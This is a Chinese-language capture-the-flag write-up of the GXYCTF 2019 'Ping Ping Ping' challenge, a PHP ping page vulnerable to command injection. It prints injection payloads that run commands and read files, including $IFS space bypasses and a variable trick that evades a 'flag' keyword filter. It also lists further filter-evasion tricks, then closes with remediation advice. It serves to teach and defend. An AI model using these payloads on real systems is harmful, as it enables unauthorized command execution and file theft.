# [GXYCTF 2019] Ping Ping Ping

## 一、题目概述
`/?ip=`

页面提供一个 `ip` 参数，后端把它拼进 `ping -c 4 <ip>` 命令后交给 `shell_exec` 执行，回显 ping 结果。这是一道典型的 **ping 命令注入**题。

## 二、漏洞原理

### 1. 命令注入的成因

后端核心逻辑大致如下：

```php
$ip = $_GET['ip'];
$a = shell_exec("ping -c 4 " . $ip);
echo "<pre>";
print_r($a);
```
用户输入的 `ip` 被**直接字符串拼接**进 shell 命令，没有做任何命令参数隔离。输入中的命令分隔符（如 `;`、`|`）会被 shell 解析，从而在 `ping` 之外追加执行任意命令。


## 三、复现步骤

### 1. 确认命令执行点

提交一个正常 IP：

```text
?ip=127.0.0.1
```
可以ping通。

### 2.追加命令
```text
?ip=127.0.0.1;ls
```
结果为：
```text
PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: seq=0 ttl=42 time=0.041 ms
64 bytes from 127.0.0.1: seq=1 ttl=42 time=0.043 ms
64 bytes from 127.0.0.1: seq=2 ttl=42 time=0.061 ms
64 bytes from 127.0.0.1: seq=3 ttl=42 time=0.044 ms

--- 127.0.0.1 ping statistics ---
4 packets transmitted, 4 packets received, 0% packet loss
round-trip min/avg/max = 0.041/0.047/0.061 ms
flag.php
index.php
```

**技巧**

**32 bytes 为windows**  
**64 bytes  为linux,同时还有seq**

直接拼接读取命令：

```text
?ip=127.0.0.1;cat flag.php
```

依次会触发不同拦截提示，据此判断过滤了什么：

- 出现 `/?ip= fxck your space!` → 空格被过滤；
- 换成空格绕过方式后出现 `fxck your symbol!` → 部分符号被过滤；
- 再往后出现 `fxck your flag!` → `flag` 字母组合被过滤。

### 3. 空格绕过

空格被过滤后，用 `$IFS$9` 代替空格（`IFS` 是 Linux 内部字段分隔符，默认可充当空白；`$9` 用于把 `$IFS` 和后面的文件名切开，避免被当成同一个变量名）。

先读取 `index.php` 确认完整过滤规则：

```text
?ip=127.0.0.1;cat$IFS$9index.php
```

回显源码后：
```
/?ip=
if (preg_match("/\&|\/|\?|\*|\<|[\x{00}-\x{20}]|\>|\'|\"|\\|\(|\)|\[|\]|\{|\}/", $ip, $match)) {
    echo preg_match("/\&|\/|\?|\*|\<|[\x{00}-\x{20}]|\>|\'|\"|\\|\(|\)|\[|\]|\{|\}/", $ip, $match);
    die("fxck your symbol!");
  } else if(preg_match("/ /", $ip)){
    die("fxck your space!");
  } else if(preg_match("/bash/", $ip)){
    die("fxck your bash!");
  } else if(preg_match("/.*f.*l.*a.*g.*/", $ip)){
    die("fxck your flag!");
  }
  $a = shell_exec("ping -c 4 ".$ip);
  echo "
";
  print_r($a);
```

### 4. 绕过 `flag` 关键词过滤

直接读 `flag.php`：

```text
?ip=127.0.0.1;cat$IFS$9flag.php
```

命中 `fxck your flag!`，因为字符串里按顺序出现了 `f l a g`。

**绕过思路：变量拼接打乱字母顺序。** `$` 未被过滤，可以先把字母 `g` 赋值给变量 `a`，命令里写 `fla$a`：

```text
?ip=127.0.0.1;a=g;cat$IFS$9fla$a.php
```

绕过原理：

- 源码字符串里 `g` 出现在前面的 `a=g` 中，`f、l、a` 出现在后面的 `fla$a` 中；
- 原始字符串不再满足 `f → l → a → g` 的先后顺序，第四道正则不命中；
- 命令执行时 `$a` 被替换成 `g`，实际读取的仍是 `flag.php`。

### 5. 获取 flag
```
<?php
$flag = "CTF2{af8a1dd3-6848-47c9-a3ce-7ac2448f0de9}";
?>
```
注意**右键查看网页源码**，在 HTML 注释或源码中即可找到 flag。

## 四、其他绕过姿势总结

### 1. 空格替代方式汇总（本题无法使用）
```
${IFS}$9
{IFS}
$IFS
${IFS}
IFS
<   重定向`cat<flag.php` 
<> 
{cat,flag.php}  花括号展开
%20   (space)
%09   (tab)
```

### 2. 读取命令替代 `cat`

当 `cat` 也被过滤时，可替换为其他文件查看命令：`tac`、`more`、`less`、`head`、`tail`、`nl`、`sort`、`uniq` 等。

## 五、防御与总结

### 漏洞成因

- 用户输入被直接拼接进系统命令，未做命令参数隔离；
- 仅依赖正则黑名单做符号与关键词过滤，覆盖面和可靠性不足；
- Web 进程具备执行 shell 命令的能力，注入后危害被放大。

### 修复建议

1. **优先避免调用系统命令**：能用语言内置函数完成的功能（如网络探测），不要再起 shell；
2. **必须调用时做参数转义**：使用 `escapeshellarg()` / `escapeshellcmd()` 对参数转义，并以参数数组形式传给命令，而不是字符串拼接；
3. **命令白名单**：对允许执行的命令、IP 格式做严格白名单校验，IP 用正则限定为合法地址格式；
4. **最小权限运行**：Web 进程以低权限用户运行，限制可访问的文件和可执行命令；
5. **黑名单不能作为主防线**：符号、空格、关键词都可通过编码、变量拼接、替代命令、管道等方式绕过，只能作为辅助检测。

### 总结

- 命令注入题的通用流程：先确认命令执行点 → 观察报错提示判断过滤层 → 先读源码审计完整规则 → 按过滤项逐个找绕过方式；
- 空格过滤的核心是找"能被 shell 当作参数分隔符、但不在黑名单内"的替代字符；
- 关键词过滤（如 `flag`）的常见绕过：变量拼接打乱顺序、字符串拼接、base64/hex 编码、通配符、替代命令；
- 读到 `.php` 源码后，敏感内容常藏在注释或变量中，可以考虑查看页面 HTML 源码。
